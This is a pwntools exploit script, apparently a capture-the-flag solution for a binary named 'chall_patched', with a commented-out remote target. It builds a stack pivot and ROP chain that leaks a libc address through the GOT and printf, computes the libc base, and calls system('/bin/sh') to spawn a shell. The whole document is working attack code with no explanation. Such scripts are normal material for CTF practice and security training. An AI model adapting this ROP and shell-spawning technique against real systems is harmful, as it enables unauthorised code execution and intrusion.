from pwn import *

e = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = e

p = process('./chall_patched')
# p = remote('62.171.183.36', 30019)

p.sendlineafter(b'choice> ', b'1')
p.sendlineafter(b'> ', b'A')
p.sendlineafter(b'> ', b'A')
p.sendlineafter(b'> ', b'1')

pop_rdi         = 0x401186
pop_rbp         = 0x40116d
ret             = 0x40101a
read            = 0x4015d0
submission_used = 0x4042e8

payload = p64(pop_rbp) + p64(0x404b90)
payload += p64(read)
payload = payload.ljust(512, b'\x00')

p.sendlineafter(b'choice> ', b'2')
p.sendafter(b'> ', payload)

p.sendlineafter(b'choice> ', b'3')

target_addr = 0x404078

payload = b'A' * 80
payload += p64(target_addr)
payload += p64(ret)
payload += p64(pop_rdi) + p64(e.got['write'])
payload += p64(e.plt['printf'])
payload += p64(0x4011b5)

p.sendlineafter(b'choice> ', b'4')

pause()

p.sendafter(b'> ', payload)

p.recvuntil(b'Application submitted for review.\n')
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - libc.symbols['write']
log.success(f'Libc Base : {hex(libc.address)}')

p.send(b'\x00' * 0x50 + p64(libc.address + 0x205d40) + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(ret) + p64(libc.symbols['system']))

p.interactive()